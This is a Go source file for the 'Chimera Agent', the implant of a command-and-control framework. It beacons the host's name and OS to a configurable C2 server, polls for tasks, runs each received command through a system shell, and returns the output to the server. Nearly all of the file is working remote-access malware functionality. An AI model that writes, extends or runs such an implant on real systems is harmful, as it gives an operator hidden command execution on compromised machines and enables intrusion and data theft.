package main

import (
	"context"
	"encoding/hex"
	"flag"
	"fmt"
	"log"
	"os"
	"os/exec"
	"os/signal"
	"runtime"
	"strings"
	"sync"
	"syscall"
	"time"

	"chimera-agent/client"
	agentconfig "chimera-agent/config"
)

func main() {
	serverURL := flag.String("server", "", "C2 server URL (overrides CHIMERA_SERVER)")
	interval := flag.Duration("interval", 0, "Beacon interval (overrides CHIMERA_INTERVAL)")
	keyHex := flag.String("key", "", "AES-256 key in hex (overrides CHIMERA_KEY)")
	flag.Parse()

	cfg, err := agentconfig.Load()
	if err != nil {
		if *keyHex == "" {
			log.Fatalf("FATAL: %v", err)
		}
		key, decErr := hex.DecodeString(*keyHex)
		if decErr != nil || len(key) != 32 {
			log.Fatal("FATAL: invalid key — must be 64 hex characters (32 bytes)")
		}
		cfg = &agentconfig.Config{
			ServerURL: "http://127.0.0.1:8443",
			Key:       key,
			Interval:  5 * time.Second,
		}
	}

	if *serverURL != "" {
		cfg.ServerURL = *serverURL
	}
	if *interval > 0 {
		cfg.Interval = *interval
	}
	if *keyHex != "" {
		key, err := hex.DecodeString(*keyHex)
		if err != nil || len(key) != 32 {
			log.Fatal("FATAL: invalid -key flag — must be 64 hex characters (32 bytes)")
		}
		cfg.Key = key
	}

	hostname, _ := os.Hostname()
	agentID := fmt.Sprintf("agent-%s-%d", hostname, os.Getpid())

	c := client.New(client.Config{
		ServerURL:   cfg.ServerURL,
		AgentID:     agentID,
		Key:         cfg.Key,
		BeaconSleep: cfg.Interval,
	})

	ctx, cancel := context.WithCancel(context.Background())
	defer cancel()

	sigCh := make(chan os.Signal, 1)
	signal.Notify(sigCh, syscall.SIGINT, syscall.SIGTERM)
	go func() {
		<-sigCh
		log.Println("[*] Shutting down…")
		cancel()
	}()

	log.Printf("[*] Chimera Agent starting")
	log.Printf("[*] ID       : %s", agentID)
	log.Printf("[*] Server   : %s", cfg.ServerURL)
	log.Printf("[*] Interval : %s", cfg.Interval)
	log.Printf("[*] OS       : %s/%s", runtime.GOOS, runtime.GOARCH)

	var wg sync.WaitGroup

	wg.Add(1)
	go func() {
		defer wg.Done()
		beaconLoop(ctx, c, hostname, cfg.Interval)
	}()

	wg.Add(1)
	go func() {
		defer wg.Done()
		taskLoop(ctx, c, cfg.Interval)
	}()

	wg.Wait()
	log.Println("[*] Agent stopped.")
}

func beaconLoop(ctx context.Context, c *client.Client, hostname string, interval time.Duration) {
	osInfo := fmt.Sprintf("%s/%s", runtime.GOOS, runtime.GOARCH)
	ticker := time.NewTicker(interval)
	defer ticker.Stop()

	if err := c.Beacon(hostname, osInfo); err != nil {
		log.Printf("[!] Beacon error: %v", err)
	} else {
		log.Println("[+] Beacon sent")
	}

	for {
		select {
		case <-ctx.Done():
			return
		case <-ticker.C:
			if err := c.Beacon(hostname, osInfo); err != nil {
				log.Printf("[!] Beacon error: %v", err)
			} else {
				log.Println("[+] Beacon sent")
			}
		}
	}
}

func taskLoop(ctx context.Context, c *client.Client, interval time.Duration) {
	ticker := time.NewTicker(interval)
	defer ticker.Stop()

	for {
		select {
		case <-ctx.Done():
			return
		case <-ticker.C:
			task, err := c.FetchTask()
			if err != nil {
				log.Printf("[!] Task fetch error: %v", err)
				continue
			}
			if task == nil {
				continue
			}

			log.Printf("[+] Received task #%d: %s", task.CmdID, task.Command)

			output := executeCommand(ctx, task.Command)

			if err := c.SendResult(task.CmdID, output); err != nil {
				log.Printf("[!] Result send error: %v", err)
			} else {
				log.Printf("[+] Result sent for task #%d", task.CmdID)
			}
		}
	}
}

func executeCommand(ctx context.Context, command string) string {
	parts := strings.Fields(command)
	if len(parts) == 0 {
		return "(empty command)"
	}

	var cmd *exec.Cmd
	if runtime.GOOS == "windows" {
		cmd = exec.CommandContext(ctx, "cmd", "/C", command)
	} else {
		cmd = exec.CommandContext(ctx, "sh", "-c", command)
	}

	out, err := cmd.CombinedOutput()
	if err != nil {
		return fmt.Sprintf("%s\nError: %v", string(out), err)
	}
	return string(out)
}
